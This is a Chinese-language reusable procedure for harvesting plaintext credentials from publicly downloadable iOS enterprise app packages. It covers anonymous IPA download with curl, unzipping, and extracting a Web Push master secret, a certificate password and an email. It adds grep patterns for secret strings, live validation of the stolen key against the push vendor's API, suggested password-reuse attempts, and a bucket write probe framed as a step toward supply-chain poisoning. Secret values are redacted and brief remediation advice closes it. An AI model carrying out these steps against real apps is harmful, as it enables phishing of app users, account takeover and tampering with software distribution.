# iOS 企业分发 IPA 的 siteConfig 明文凭据取证（可复用流程）

## 结论
Cocos-creator 系 iOS 马甲包（Cocos 生成的 `creatorMainProj.app`）把服务端配置整块打进 IPA：
`Payload/creatorMainProj.app/siteConfig` 是**明文 JSON**，匿名下载 IPA 后 unzip 即可读到：

```json
{
  "data": {
    "engageLabWebPush": {
      "webKey": "<REDACTED:24hex>",
      "webMasterSecret": "<REDACTED:24hex>"
    },
    "channelGlobalConfig": {
      "downloadList": [
        {"type": 2, "value": "itms-services://?action=download-manifest&url=https://<OSS_HOST>/<path>/<app>.plist"},
        {"type": 3, "certPassword": "<REDACTED>", "isUseP12Cert": false,
         "value": "https://<OSS_ACCEL_HOST>/cocos/<x>/<id>.mobileconfig"}
      ]
    },
    "brandLogoUse": {"findUs": {"backEmail": "<REDACTED>"}}
  }
}
```

- `webMasterSecret` 是 Web Push **主密钥**，本应只存服务端；拿到即可代表该租户向订阅用户群发任意通知（钓鱼/仿冒客服/充值地址诱导），前提是该 key 在线仍有效。
- `certPassword` + `mobileconfig` URL：企业分发配置口令，可与后台上传面做口令复用尝试。
- `backEmail`：客服邮箱，社工/口令复用线索。

## 复现步骤

### 0) 前置
- 分发链入口：`itms-services://?action=download-manifest&url=https://<host>/<path>/xxx.plist`，或直接拿到 IPA 对象直链。
- 对象匿名可读（GET 200）。
- 本地：`curl`、`unzip`、`python3`（读 JSON）/`strings`。
- 本机挂系统代理时：`curl --noproxy '*'`；Python `requests.Session().trust_env=False`。否则代理页会造出假 200。

### 1) 判型：HEAD
```bash
curl -skI --noproxy '*' 'https://<OSS_HOST>/<path>/<app>.ipa'
# 200 OK / Content-Length: 6xxxxxxx / ETag: "<32hex>"
```

### 2) 下载 + 完整性
```bash
curl -sk --noproxy '*' -o app.ipa 'https://<OSS_HOST>/<path>/<app>.ipa'
md5sum app.ipa     # 期望等于 ETag 去引号值，用于确认未被 CDN 篡改/截断
```

### 3) 解包（只取配置层）
```bash
unzip -o -q app.ipa -d ipa_x
ls ipa_x/Payload/          # 例：creatorMainProj.app
```

### 4) 读 siteConfig（核心判据）
```bash
python3 - <<'PY'
import json, glob
for p in glob.glob('ipa_x/Payload/*.app/siteConfig'):
    d = json.load(open(p, encoding='utf-8')).get('data', {})
    print('[+]', p)
    print('    engageLabWebPush:', d.get('engageLabWebPush'))
    for dl in d.get('channelGlobalConfig', {}).get('downloadList', []):
        print('    downloadList:', dl)
    print('    backEmail:', d.get('brandLogoUse', {}).get('findUs', {}).get('backEmail'))
PY
```
命中判据：`engageLabWebPush` 里 `webKey` 与 `webMasterSecret` **成对**以明文出现（各 24 位 hex），且同文件存在 `certPassword`。

### 5) 兜底（siteConfig 改名/不存在时）
```bash
unzip -l app.ipa | grep -iE 'siteConfig|config|\.plist$'
strings -a ipa_x/Payload/*.app/* 2>/dev/null | grep -iE 'webMasterSecret|engageLab|certPassword|aliyuncs\.com' | head -50
```
Flutter 壳改看 `Payload/*.app/Frameworks/App.framework/App`；RN 壳看 `Payload/*.app/main.jsbundle` 与 `assets/`。

## 有效性边界（务必分开写）
1. 本流程**只坐实**「服务端凭据以明文随公开包分发」，是静态、确定性的结论。
2. 在线有效性必须另验：
   - EngageLab：`POST https://webpushapi-{sgp,hk,defra,usva}.engagelab.com/v4/push/validate`，Basic 认证 `webKey:webMasterSecret`；<b>不要</b>用 `global-sis.engagelab.com/v1/get-sisaddr` 判真伪（真/假 key 同码 `{"code":2001,"msg":"invalid appkey"}`，无差分）。
   - 详细错误码与受众清点见 kb：`engagelab-webpush-mastersecret-validate-and-audience`、`engagelab-webpush-21038-no-push-permission`。
3. 包内通常**无可用私钥**：`grep -iE 'LTAI|AKIA'`、`find -name '*.p12'`、`openssl pkcs7 -print_certs -in embedded.mobileprovision` 只出公开证书链；`isUseP12Cert=false`、`certBucketUrl=""` 时，`certPassword` 对应的是 mobileconfig/webClip，不构成企业签名伪造。
4. 想走供应链投毒（替换 IPA/plist）必须先验桶权限：
   ```bash
   curl -sk --noproxy '*' 'https://<OSS_HOST>/?list-type=2&max-keys=1'          # 403 AccessDenied
   curl -sk --noproxy '*' -X PUT --data 'x' 'https://<OSS_HOST>/<path>/probe.txt'  # 403 AccessDenied ... because of bucket acl
   ```
   两者 403 即证否，不要继续尝试写。

## 常见失败原因
- 拿"代理页"当 200：没加 `--noproxy '*'`，返回的是上游代理的 HTML；用 `curl -w '%{size_download} %{content_type}'` 校尺寸。
- 只拿到 `xxx.plist`（1~2KB）没拿 IPA：plist 里只有 bundle-id/版本/icon，凭据在 IPA 内。
- `unzip` 报 `Payload/` 下有多个 .app（内嵌扩展）：对 `*.app/siteConfig` 逐个 glob，不要只解一个。
- `siteConfig` 是二进制 plist：用 `plistlib.load(fp)` 而不是 `json.load`。
- 对象 403/超时：分发桶常带 Referer 或签名 URL 限制，先从落地页/客服链接取带参直链，再直连。

## 修复建议（给目标方）
- 从客户端分发包的 siteConfig 移除 `webMasterSecret`、`certPassword`、客服邮箱与内部上传路径，只保留公开可用的 appKey/webKey。
- 轮换已泄露的 Web Push 主密钥与分发证书口令。
- 分发 OSS 桶启用签名 URL/Referer 校验与最小权限 RAM 策略，禁止匿名 list/put。